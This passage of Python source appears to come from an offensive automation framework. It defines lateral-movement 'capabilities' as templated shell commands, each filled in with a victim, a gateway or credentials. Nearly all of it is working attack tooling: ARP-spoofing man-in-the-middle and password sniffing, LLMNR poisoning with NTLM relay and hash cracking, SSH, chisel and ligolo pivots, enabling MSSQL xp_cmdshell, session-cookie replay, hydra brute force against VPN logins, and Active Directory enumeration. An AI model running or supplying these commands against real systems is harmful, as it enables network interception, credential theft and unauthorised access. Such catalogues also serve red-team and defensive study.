            ("bash", "timeout 20 ettercap -T -q -M arp:remote /'{victim}'/ /'{gateway}'/ -i '{iface}' >> {tmp} 2>&1"),
            cl("ARP|Victim|mitm"),
        ], timeout_class="short"),
        op("Bettercap Mitm", "lateral_arp_spoof_bettercap.txt", [
            seed_t(),
            ("bash", "timeout 20 bettercap -iface '{iface}' -eval 'set arp.spoof.targets {victim}; arp.spoof on; net.sniff on' >> {tmp} 2>&1"),
            cl("arp.spoof|sniff"),
        ], timeout_class="short"),
        op("Capture Traffic", "lateral_arp_spoof_capture.txt", [
            seed_t(),
            ("bash", "timeout 25 tcpdump -i '{iface}' -w {artifacts}/mitm.pcap 'host {victim}' 2>/dev/null >> {tmp}"),
            ("bash", "ls -la {artifacts}/mitm.pcap >> {tmp} 2>&1"),
            cl("pcap|^[d-]"),
        ], timeout_class="short", artifact=("{artifacts}/mitm.pcap", "pcap")),
        op("Url Sniff", "lateral_arp_spoof_urls.txt", [
            seed_t(),
            ("bash", "timeout 20 urlsnarf -i '{iface}' >> {tmp} 2>&1"),
            cl("GET|http"),
        ], timeout_class="short"),
        op("Password Sniff", "lateral_arp_spoof_passwords.txt", [
            seed_t(),
            ("bash", "timeout 20 dsniff -i '{iface}' >> {tmp} 2>&1"),
            cl("password|login|user"),
        ], timeout_class="short"),
        op("Arp Cache Verify", "lateral_arp_spoof_cache.txt", [
            seed_t(),
            ("bash", "ip neigh show >> {tmp} 2>&1"),
            cl("lladdr"),
        ], noise="silent"),
        op("Restore Arp", "lateral_arp_spoof_restore.txt", [
            seed_t(),
            ("bash", "ip neigh flush all >> {tmp} 2>&1; echo flushed >> {tmp}"),
            cl("flushed"),
        ]),
        op("One Way Check", "lateral_arp_spoof_oneway.txt", [
            seed_t(),
            ("bash", "timeout 15 arpspoof -i '{iface}' -t '{victim}' -c both '{gateway}' >> {tmp} 2>&1"),
            cl("arp"),
        ], timeout_class="short"),
    ])

cap("lateral.llmnr-nbtns-poison", "LLMNR NBTNS POISON",
    "Harvest internal authentication through name resolution poisoning",
    "R2", "medium", [{"key": "iface", "type": "text", "required": False, "default": ""}], [
        op("Poison All", "lateral_llmnr_poison_all.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 60 responder -I '{iface}' -rdwPv >> {tmp} 2>&1"),
            cl("NTLMv2|Hash|LLMNR"),
        ], timeout_class="long"),
        op("Wpad Poison", "lateral_llmnr_poison_wpad.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 45 responder -I '{iface}' -wPv >> {tmp} 2>&1"),
            cl("WPAD|NTLM"),
        ], timeout_class="long"),
        op("Analyze Only", "lateral_llmnr_poison_analyze.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 45 responder -I '{iface}' -A >> {tmp} 2>&1"),
            cl("LLMNR|NBT-NS|mDNS"),
        ], noise="silent", timeout_class="long"),
        op("Fingerprint Mode", "lateral_llmnr_poison_finger.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 30 responder -I '{iface}' -Fv >> {tmp} 2>&1"),
            cl("Fingerprint|OS"),
        ], noise="silent", timeout_class="short"),
        op("Inveigh Windows", "lateral_llmnr_poison_inveigh.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 45 Inveigh -LLMNR Y -NBNS Y -mDNS Y -Tool 1 >> {tmp} 2>&1"),
            cl("LLMNR|NBNS|Spoofer"),
        ], timeout_class="long"),
        op("Ldap Relay", "lateral_llmnr_poison_relay.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 45 ntlmrelayx.py -t 'ldap://{rhost}' --no-validate -wh wpad >> {tmp} 2>&1"),
            cl("Servers started|SUCCESS"),
        ], timeout_class="long"),
        op("Llmrn Sniff", "lateral_llmnr_poison_sniff.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 30 tshark -i '{iface}' -Y llmnr -a duration:25 >> {tmp} 2>&1"),
            cl("LLMNR|Query|Name"),
        ], noise="silent", timeout_class="short"),
        op("Nbns Sniff", "lateral_llmnr_poison_nbns.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 30 tshark -i '{iface}' -Y nbns -a duration:25 >> {tmp} 2>&1"),
            cl("NBNS|Name"),
        ], noise="silent", timeout_class="short"),
        op("Netbios Sweep", "lateral_llmnr_poison_nbtscan.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("nbtscan", "timeout 60 nbtscan -r '{cidr}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ]),
        op("Crack Ntlmv1", "lateral_llmnr_poison_crack1.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("hashcat", "hashcat -m 5500 -a 0 {artifacts}/netntlmv1.hash {wl:passwords} --quiet --potfile-disable >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Crack Ntlmv2", "lateral_llmnr_poison_crack2.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("hashcat", "hashcat -m 5600 -a 0 {artifacts}/netntlmv2.hash {wl:passwords} --quiet --potfile-disable >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Traffic Verify", "lateral_llmnr_poison_verify.txt", [
            ("printf", "printf 'verify\\n' > {tmp}"),
            ("bash", "timeout 20 tcpdump -nni '{iface}' -c 20 'port 5355 or port 137' >> {tmp} 2>&1"),
            cl("IP|>"),
        ], noise="silent", timeout_class="short"),
    ])

cap("lateral.port-forward", "PORT FORWARD",
    "Build forwards and tunnels to reach hidden segments",
    "R2", "low", [{"key": "rhost", "type": "target", "required": True},
                   {"key": "username", "type": "username", "required": False, "default": "root"},
                   {"key": "password", "type": "password", "required": False, "default": ""},
                   {"key": "bind-port", "type": "port", "required": False, "default": "1080"},
                   {"key": "dest-host", "type": "target", "required": False},
                   {"key": "dest-port", "type": "port", "required": False, "default": "445"}], [
        op("Local Forward", "lateral_port_forward_local.txt", [
            seed_r(),
            ("bash", "timeout 12 ssh -N -L '{bind-port}:{dest-host}:{dest-port}' -o StrictHostKeyChecking=no '{username}@{rhost}' >> {tmp} 2>&1"),
            ("bash", "ss -tlnp 2>/dev/null | grep ':{bind-port}' >> {tmp}"),
            cl(":{bind-port}"),
        ], timeout_class="short"),
        op("Dynamic Socks", "lateral_port_forward_socks.txt", [
            seed_r(),
            ("bash", "timeout 12 ssh -N -D '{bind-port}' -o StrictHostKeyChecking=no '{username}@{rhost}' >> {tmp} 2>&1"),
            ("bash", "ss -tlnp 2>/dev/null | grep ':{bind-port}' >> {tmp}"),
            cl(":{bind-port}"),
        ], timeout_class="short"),
        op("Reverse Forward", "lateral_port_forward_reverse.txt", [
            seed_r(),
            ("bash", "timeout 12 ssh -N -R '{bind-port}:127.0.0.1:{dest-port}' -o StrictHostKeyChecking=no '{username}@{rhost}' >> {tmp} 2>&1"),
            cl("forward|remote"),
        ], timeout_class="short"),
        op("Socat Tcp", "lateral_port_forward_socat.txt", [
            seed_r(),
            ("bash", "timeout 12 socat TCP-LISTEN:'{bind-port}',fork,reuseaddr TCP:'{dest-host}:{dest-port}' >> {tmp} 2>&1"),
            cl("socat|listening"),
        ], timeout_class="short"),
        op("Socat Udp", "lateral_port_forward_socatudp.txt", [
            seed_r(),
            ("bash", "timeout 12 socat UDP-LISTEN:'{bind-port}',fork,reuseaddr UDP:'{dest-host}:{dest-port}' >> {tmp} 2>&1"),
            cl("socat|listening"),
        ], timeout_class="short"),
        op("Chisel Server", "lateral_port_forward_chisel.txt", [
            seed_r(),
            ("bash", "timeout 12 chisel server --reverse --port '{bind-port}' >> {tmp} 2>&1"),
            cl("Listening|server"),
        ], timeout_class="short"),
        op("Ligolo Proxy", "lateral_port_forward_ligolo.txt", [
            seed_r(),
            ("bash", "timeout 12 ligolo-proxy -selfcert -laddr '0.0.0.0:{bind-port}' >> {tmp} 2>&1"),
            cl("Listening|ligolo"),
        ], timeout_class="short"),
        op("Sshuttle Subnet", "lateral_port_forward_sshuttle.txt", [
            seed_r(),
            ("bash", "timeout 12 sshuttle -r '{username}@{rhost}' '{dest-host}/24' >> {tmp} 2>&1"),
            cl("Connected|tunnel"),
        ], timeout_class="short"),
        op("Forward Verify", "lateral_port_forward_verify.txt", [
            seed_r(),
            ("bash", "ss -tlnp 2>/dev/null >> {tmp}"),
            ("bash", "nc -zv -w 2 127.0.0.1 '{bind-port}' >> {tmp} 2>&1"),
            cl(":{bind-port}|succeeded"),
        ]),
        op("Route Add", "lateral_port_forward_route.txt", [
            seed_r(),
            ("bash", "ip route add '{dest-host}/32' dev tun0 2>&1 >> {tmp}"),
            ("bash", "ip route | grep '{dest-host}' >> {tmp}"),
            cl("{dest-host}"),
        ]),
        op("Forward Script", "lateral_port_forward_script.txt", [
            seed_r(),
            ("printf", "printf '#!/bin/sh\\nssh -N -L %s:%s:%s %s@%s\\n' '{bind-port}' '{dest-host}' '{dest-port}' '{username}' '{rhost}' > {artifacts}/forward.sh 2>> {tmp}"),
            ("bash", "chmod +x {artifacts}/forward.sh >> {tmp} 2>&1"),
            cl("ssh -N"),
        ], artifact=("{artifacts}/forward.sh", "sh")),
    ])

cap("lateral.socks-pivot", "SOCKS PIVOT",
    "Route tooling through proxies to blend with normal traffic",
    "R2", "low", RHOST_CRED + [{"key": "proxy", "type": "text", "required": False, "default": "127.0.0.1:1080"}], [
        op("Socks Establish", "lateral_socks_pivot_establish.txt", [
            seed_r(),
            ("bash", "timeout 12 ssh -N -D 1080 -o StrictHostKeyChecking=no '{username}@{rhost}' >> {tmp} 2>&1"),
            ("bash", "ss -tlnp 2>/dev/null | grep ':1080' >> {tmp}"),
            cl(":1080"),
        ], timeout_class="short"),
        op("Curl Through", "lateral_socks_pivot_curl.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 20 --socks5-hostname '{proxy}' 'http://{rhost}/' >> {tmp} 2>&1"),
            cl("html|HTTP|title"),
        ]),
        op("Nmap Through", "lateral_socks_pivot_nmap.txt", [
            seed_r(),
            ("bash", "timeout 120 proxychains4 -q nmap -sT -Pn -n --top-ports 100 '{rhost}' >> {tmp} 2>&1"),
            cl("open|filtered"),
        ], timeout_class="long"),
        op("Nxc Through", "lateral_socks_pivot_nxc.txt", [
            seed_r(),
            ("bash", "timeout 120 proxychains4 -q nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ], timeout_class="long"),
        op("Impacket Through", "lateral_socks_pivot_impacket.txt", [
            seed_r(),
            ("bash", "timeout 120 proxychains4 -q wmiexec.py '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Enum Through", "lateral_socks_pivot_enum.txt", [
            seed_r(),
            ("bash", "timeout 120 proxychains4 -q enum4linux-ng -A '{rhost}' >> {tmp} 2>&1"),
            cl("Users|Shares|Domain"),
        ], timeout_class="long"),
        op("Proxy Chain Config", "lateral_socks_pivot_config.txt", [
            seed_r(),
            ("printf", "printf 'strict_chain\\nproxy_dns\\n[ProxyList]\\nsocks5 %s\\n' '{proxy}' > {artifacts}/proxychains.conf 2>> {tmp}"),
            ("bash", "cat {artifacts}/proxychains.conf >> {tmp}"),
            cl("socks5"),
        ], artifact=("{artifacts}/proxychains.conf", "conf")),
        op("Port Verify", "lateral_socks_pivot_port.txt", [
            seed_r(),
            ("bash", "nc -zv -w 2 '{proxy}' >> {tmp} 2>&1"),
            cl("succeeded|open"),
        ]),
        op("Chisel Client", "lateral_socks_pivot_chisel.txt", [
            seed_r(),
            ("bash", "timeout 12 chisel client '{rhost}:8080' 'R:socks' >> {tmp} 2>&1"),
            cl("Connected|socks"),
        ], timeout_class="short"),
        op("Ligolo Agent Line", "lateral_socks_pivot_ligolo.txt", [
            seed_r(),
            ("printf", "printf './agent -connect %s:11601 -ignore-cert\\n' '{lhost}' > {artifacts}/agent_line.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/agent_line.txt >> {tmp}"),
            cl("agent"),
        ], artifact=("{artifacts}/agent_line.txt", "txt")),
        op("Browser Proxy Note", "lateral_socks_pivot_browser.txt", [
            seed_r(),
            ("printf", "printf 'SOCKS5 %s - use FoxyProxy or firefox manual proxy\\n' '{proxy}' > {artifacts}/proxy_note.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/proxy_note.txt >> {tmp}"),
            cl("SOCKS"),
        ], artifact=("{artifacts}/proxy_note.txt", "txt")),
    ])

cap("lateral.mssql-pivot", "MSSQL PIVOT",
    "Use MSSQL for execution and linked server traversal",
    "R3", "medium", RHOST_CRED, [
        op("Auth Test", "lateral_mssql_pivot_auth.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Xpcmdshell", "lateral_mssql_pivot_xp.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Enable Xpcmdshell", "lateral_mssql_pivot_enable.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q \"EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;\" >> {tmp} 2>&1"),
            cl("configuration option|SUCCESS"),
        ], noise="medium"),
        op("Linked Servers", "lateral_mssql_pivot_links.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'EXEC sp_linkedservers' >> {tmp} 2>&1"),
            cl("SRV_NAME|linked"),
        ], noise="silent"),
        op("Link Exec", "lateral_mssql_pivot_linkexec.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -M mssql_priv -o 'ACTION=privesc,USER=sa,COMMAND=whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ], timeout_class="long"),
        op("Priv Escalate", "lateral_mssql_pivot_priv.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -M mssql_priv >> {tmp} 2>&1"),
            cl("sysadmin|IMPERSONATE|SUCCESS"),
        ]),
        op("Version Query", "lateral_mssql_pivot_version.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'SELECT @@version' >> {tmp} 2>&1"),
            cl("Microsoft SQL Server"),
        ], noise="silent"),
        op("Hostname Query", "lateral_mssql_pivot_host.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'SELECT HOST_NAME()' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ]),
        op("Nmap Scripts", "lateral_mssql_pivot_nmap.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p1433 --script ms-sql-info,ms-sql-empty-password '{rhost}' >> {tmp} 2>&1"),
            cl("ms-sql|Instance"),
        ], noise="silent"),
        op("Client Session", "lateral_mssql_pivot_client.txt", [
            seed_r(),
            ("bash", "timeout 45 mssqlclient.py '{username}:{password}@{rhost}' -windows-auth >> {tmp} 2>&1"),
            cl("SQL|Login"),
        ], timeout_class="long"),
        op("Tds Probe", "lateral_mssql_pivot_tds.txt", [
            seed_r(),
            ("bash", "timeout 10 nc -vz '{rhost}' 1433 >> {tmp} 2>&1"),
            cl("succeeded|open"),
        ], noise="silent"),
    ])

cap("lateral.session-hijack", "SESSION HIJACK",
    "Reuse live web and OS sessions without re-authenticating",
    "R2", "low", [{"key": "url", "type": "url", "required": False},
                   {"key": "cookie", "type": "text", "required": False},
                   {"key": "rhost", "type": "target", "required": True},
                   {"key": "username", "type": "username", "required": False, "default": ""},
                   {"key": "password", "type": "password", "required": False, "default": ""}], [
        op("Cookie Replay", "lateral_session_hijack_cookie.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 20 -H 'Cookie: {cookie}' -o /dev/null -w '%{http_code}\\n' '{url}/' >> {tmp} 2>&1"),
            ("bash", "curl -sk --max-time 20 -o /dev/null -w '%{http_code}\\n' '{url}/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Admin Replay", "lateral_session_hijack_admin.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 20 -H 'Cookie: {cookie}' '{url}/admin' | head -c 400 >> {tmp} 2>&1"),
            cl("admin|dashboard|logout"),
        ]),
        op("Cookie Mine", "lateral_session_hijack_mine.txt", [
            seed_r(),
            ("bash", "timeout 25 tshark -i '{iface}' -Y 'http.cookie' -T fields -e http.cookie -a duration:20 >> {tmp} 2>&1"),
            cl("="),
        ], noise="silent", timeout_class="short"),
        op("Set Cookie Mine", "lateral_session_hijack_setcookie.txt", [
            seed_r(),
            ("bash", "timeout 25 tshark -i '{iface}' -Y 'http.set_cookie' -T fields -e http.set_cookie -a duration:20 >> {tmp} 2>&1"),
            cl("="),
        ], noise="silent", timeout_class="short"),
        op("Smb Sessions", "lateral_session_hijack_smb.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M loggedon >> {tmp} 2>&1"),
            cl("USERNAME|SESSION"),
        ]),
        op("Query Users", "lateral_session_hijack_users.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'query user' >> {tmp} 2>&1"),
            cl("USERNAME|SESSIONNAME"),
        ]),
        op("Rdp Shadow Probe", "lateral_session_hijack_shadow.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'qwinsta' >> {tmp} 2>&1"),
            cl("SESSIONNAME|rdp-tcp"),
        ]),
        op("Fixation Templates", "lateral_session_hijack_nuclei.txt", [
            seed_r(),
            ("nuclei", "nuclei -u '{url}' -tags session,token -silent -nc >> {tmp} 2>&1"),
            cl("session|token|\\["),
        ], timeout_class="long"),
        op("Bearer Replay", "lateral_session_hijack_bearer.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 20 -H 'Authorization: Bearer {cookie}' -o /dev/null -w '%{http_code}\\n' '{url}/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Session Artifact", "lateral_session_hijack_artifact.txt", [
            seed_r(),
            ("printf", "printf 'url=%s\\ncookie=%s\\nhost=%s\\n' '{url}' '{cookie}' '{rhost}' > {artifacts}/session.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/session.txt >> {tmp}"),
            cl("cookie="),
        ], artifact=("{artifacts}/session.txt", "txt")),
        op("Hijack Proof", "lateral_session_hijack_proof.txt", [
            seed_r(),
            ("bash", "{ curl -sk -o /dev/null -w 'with=%{http_code}\\n' -H 'Cookie: {cookie}' '{url}/'; curl -sk -o /dev/null -w 'without=%{http_code}\\n' '{url}/'; } >> {tmp} 2>&1"),
            cl("with=|without="),
        ]),
    ])

cap("lateral.internal-web-pivot", "INTERNAL WEB PIVOT",
    "Enumerate internal-only web apps that never see the internet",
    "R2", "low", [{"key": "rhost", "type": "target", "required": True},
                   {"key": "port", "type": "port", "required": False, "default": "80"}], [
        op("Root Probe", "lateral_internal_web_pivot_root.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code} %{size_download}\\n' 'http://{rhost}:{port}/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Title Pull", "lateral_internal_web_pivot_title.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'http://{rhost}:{port}/' | grep -oE '<title>[^<]*' | head -3 >> {tmp} 2>&1"),
            cl("title"),
        ], noise="silent"),
        op("Tech Detect", "lateral_internal_web_pivot_tech.txt", [
            seed_r(),
            ("bash", "curl -skI --max-time 15 'http://{rhost}:{port}/' >> {tmp} 2>&1"),
            cl("server:|x-powered-by"),
        ], noise="silent"),
        op("Path Fuzz", "lateral_internal_web_pivot_fuzz.txt", [
            seed_r(),
            ("ffuf", "ffuf -u 'http://{rhost}:{port}/FUZZ' -w {wl:dirs} -mc 200,301,302,401,403 -ac -s -t 20 >> {tmp} 2>&1"),
            cl("^[A-Za-z0-9_.-]+"),
        ], timeout_class="crawl"),
        op("Default Login", "lateral_internal_web_pivot_login.txt", [
            seed_r(),
            ("bash", "for p in /login /admin /manager/html /console; do printf '%s ' $p; curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 8 'http://{rhost}:{port}'$p; done >> {tmp} 2>&1"),
            cl("^/[a-z/]+ [0-9]{3}"),
        ]),
        op("Actuator", "lateral_internal_web_pivot_actuator.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'http://{rhost}:{port}/actuator' 'http://{rhost}:{port}/actuator/env' >> {tmp} 2>&1"),
            cl("_links|propertySources"),
        ], noise="silent"),
        op("Version Script", "lateral_internal_web_pivot_version.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p'{port}' -sV '--version-light' '{rhost}' >> {tmp} 2>&1"),
            cl("open|http"),
        ], noise="silent"),
        op("Enum Script", "lateral_internal_web_pivot_enum.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p'{port}' --script http-enum '{rhost}' >> {tmp} 2>&1"),
            cl("http-|Found"),
        ]),
        op("Nuclei", "lateral_internal_web_pivot_nuclei.txt", [
            seed_r(),
            ("nuclei", "nuclei -u 'http://{rhost}:{port}' -severity critical,high -silent -nc >> {tmp} 2>&1"),
            cl("CVE-|critical|high"),
        ], timeout_class="long"),
        op("Screenshot", "lateral_internal_web_pivot_shot.txt", [
            seed_r(),
            ("bash", "timeout 40 gowitness scan single --url 'http://{rhost}:{port}' --screenshot-path {artifacts} >> {tmp} 2>&1"),
            cl("screenshot|png"),
        ]),
        op("Web Map Artifact", "lateral_internal_web_pivot_map.txt", [
            seed_r(),
            ("printf", "printf 'http://%s:%s/ - %s\\n' '{rhost}' '{port}' \"$(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 'http://{rhost}:{port}/')\" > {artifacts}/web_map.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/web_map.txt >> {tmp}"),
            cl("http://"),
        ], artifact=("{artifacts}/web_map.txt", "txt")),
    ])

cap("lateral.vpn-internal-access", "VPN INTERNAL ACCESS",
    "Attack and use VPN concentrators for segment access",
    "R3", "low", [{"key": "rhost", "type": "target", "required": True},
                   {"key": "username", "type": "username", "required": False, "default": "test"},
                   {"key": "password", "type": "password", "required": False, "default": "test"}], [
        op("Ike Probe", "lateral_vpn_ike.txt", [
            seed_r(),
            ("ike-scan", "timeout 30 ike-scan -M -A '{rhost}' >> {tmp} 2>&1"),
            cl("Handshake|SA="),
        ], noise="low"),
        op("Ike Version", "lateral_vpn_ikever.txt", [
            seed_r(),
            ("nmap", "nmap -sU -Pn -n -p500 --script ike-version '{rhost}' >> {tmp} 2>&1"),
            cl("ike|vendor"),
        ], noise="silent"),
        op("Nat T Probe", "lateral_vpn_natt.txt", [
            seed_r(),
            ("nmap", "nmap -sU -Pn -n -p4500 '{rhost}' >> {tmp} 2>&1"),
            cl("open|4500"),
        ], noise="silent"),
        op("Fortinet Portal", "lateral_vpn_fortinet.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'https://{rhost}/remote/login' >> {tmp} 2>&1"),
            cl("login|fortinet|sslvpn"),
        ], noise="silent"),
        op("Globalprotect", "lateral_vpn_gp.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'https://{rhost}/global-protect/login.esp' >> {tmp} 2>&1"),
            cl("global-protect|portal"),
        ], noise="silent"),
        op("Citrix Portal", "lateral_vpn_citrix.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'https://{rhost}/vpn/index.html' >> {tmp} 2>&1"),
            cl("citrix|vpn"),
        ], noise="silent"),
        op("Vpn Templates", "lateral_vpn_templates.txt", [
            seed_r(),
            ("nuclei", "nuclei -u 'https://{rhost}' -tags vpn,fortinet,citrix,pulse -severity critical,high -silent -nc >> {tmp} 2>&1"),
            cl("CVE-|vulnerable"),
        ], timeout_class="long"),
        op("Tls Audit", "lateral_vpn_tls.txt", [
            seed_r(),
            ("bash", "timeout 40 sslscan --no-colour '{rhost}:443' >> {tmp} 2>&1"),
            cl("SSLv|TLSv1\\.[01]|expired"),
        ], noise="silent"),
        op("Login Brute", "lateral_vpn_brute.txt", [
            seed_r(),
            ("bash", "timeout 60 hydra -l '{username}' -P {wl:passwords} -t 2 -f 'https-get://{rhost}/remote/logincheck' >> {tmp} 2>&1"),
            cl("password:"),
        ], noise="screaming", timeout_class="long"),
        op("Openvpn Config", "lateral_vpn_openvpn.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'http://{rhost}/openvpn' >> {tmp} 2>&1"),
            cl("client|remote"),
        ], noise="silent"),
        op("Tun Check", "lateral_vpn_tun.txt", [
            seed_r(),
            ("bash", "ip -4 addr show tun0 2>/dev/null >> {tmp}"),
            ("bash", "ip route | grep tun0 >> {tmp}"),
            cl("tun0|inet"),
        ], noise="silent"),
        op("Vpn Report", "lateral_vpn_report.txt", [
            seed_r(),
            ("printf", "printf 'vpn=%s ike=%s portal=%s\\n' '{rhost}' \"$(timeout 10 ike-scan -M '{rhost}' 2>/dev/null | grep -c 'SA=')\" \"$(curl -sk -o /dev/null -w '%{http_code}' --max-time 8 'https://{rhost}/')\" > {artifacts}/vpn_report.txt 2>> {tmp}"),
            ("bash", "cat {artifacts}/vpn_report.txt >> {tmp}"),
            cl("vpn="),
        ], artifact=("{artifacts}/vpn_report.txt", "txt")),
    ])

cap("lateral.ad-recon", "AD RECON",
    "Map the domain quietly through LDAP and SMB",
    "R2", "low", RHOST_DOM, [
        op("Domain Info", "lateral_ad_recon_domain.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' --query '(objectClass=domain)' >> {tmp} 2>&1"),
            cl("domain|SUCCESS"),
        ], noise="silent"),
        op("Users Pull", "lateral_ad_recon_users.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --users >> {tmp} 2>&1"),
            ("bash", "grep -oE '\\\\[a-zA-Z0-9._-]+$' {tmp} | sed 's/.*\\\\//' | sort -u > {artifacts}/users.txt 2>/dev/null"),
            ("bash", "wc -l {artifacts}/users.txt >> {tmp}"),
            cl("USERNAME|^[0-9]"),
        ], artifact=("{artifacts}/users.txt", "txt")),
        op("Groups Pull", "lateral_ad_recon_groups.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --groups >> {tmp} 2>&1"),
            cl("GROUP|SUCCESS"),
        ]),
        op("Password Policy", "lateral_ad_recon_policy.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --pass-pol >> {tmp} 2>&1"),
            cl("Lockout|Minimum"),
        ], noise="silent"),
        op("Admin Count", "lateral_ad_recon_admin.txt", [
            seed_r(),
            ("ldapsearch", "timeout 45 ldapsearch -x -H 'ldap://{rhost}' -D '{username}@{domain}' -w '{password}' -b 'DC={domain}' '(adminCount=1)' sAMAccountName >> {tmp} 2>&1"),
            cl("sAMAccountName"),
        ], noise="silent"),
        op("Spn Users", "lateral_ad_recon_spn.txt", [
            seed_r(),
            ("ldapsearch", "timeout 45 ldapsearch -x -H 'ldap://{rhost}' -D '{username}@{domain}' -w '{password}' -b 'DC={domain}' '(&(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName >> {tmp} 2>&1"),
            cl("servicePrincipalName"),
        ], noise="silent"),
        op("Asrep Users", "lateral_ad_recon_asrep.txt", [
            seed_r(),
            ("ldapsearch", "timeout 45 ldapsearch -x -H 'ldap://{rhost}' -D '{username}@{domain}' -w '{password}' -b 'DC={domain}' '(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName >> {tmp} 2>&1"),
            cl("sAMAccountName"),
        ], noise="silent"),
        op("Trusts", "lateral_ad_recon_trusts.txt", [
            seed_r(),
            ("rpcclient", "timeout 30 rpcclient '{rhost}' -U '{username}%{password}' -c 'enumdomtrusts' >> {tmp} 2>&1"),
            cl("trust|domain"),
        ]),
        op("Machine Quota", "lateral_ad_recon_quota.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' -M machine_account_quota >> {tmp} 2>&1"),
            cl("quota|SUCCESS"),
        ], noise="silent"),
        op("Delegation", "lateral_ad_recon_deleg.txt", [
            seed_r(),
            ("bash", "timeout 90 findDelegation.py '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Unconstrained|Constrained|RBCD"),
        ], timeout_class="long"),
        op("Ad Map Artifact", "lateral_ad_recon_map.txt", [
            seed_r(),
            ("bash", "{ echo '# domain'; nxc ldap '{rhost}' -u '{username}' -p '{password}' 2>/dev/null | head -5; echo '# users'; head -50 {artifacts}/users.txt 2>/dev/null; } > {artifacts}/ad_map.txt"),
            ("bash", "sha256sum {artifacts}/ad_map.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/ad_map.txt", "txt")),
        op("Sid Brute", "lateral_ad_recon_sid.txt", [
            seed_r(),
            ("bash", "timeout 90 lookupsid.py '{username}:{password}@{rhost}' >> {tmp} 2>&1"),
            cl("SidTypeUser"),
        ], timeout_class="long"),
    ])

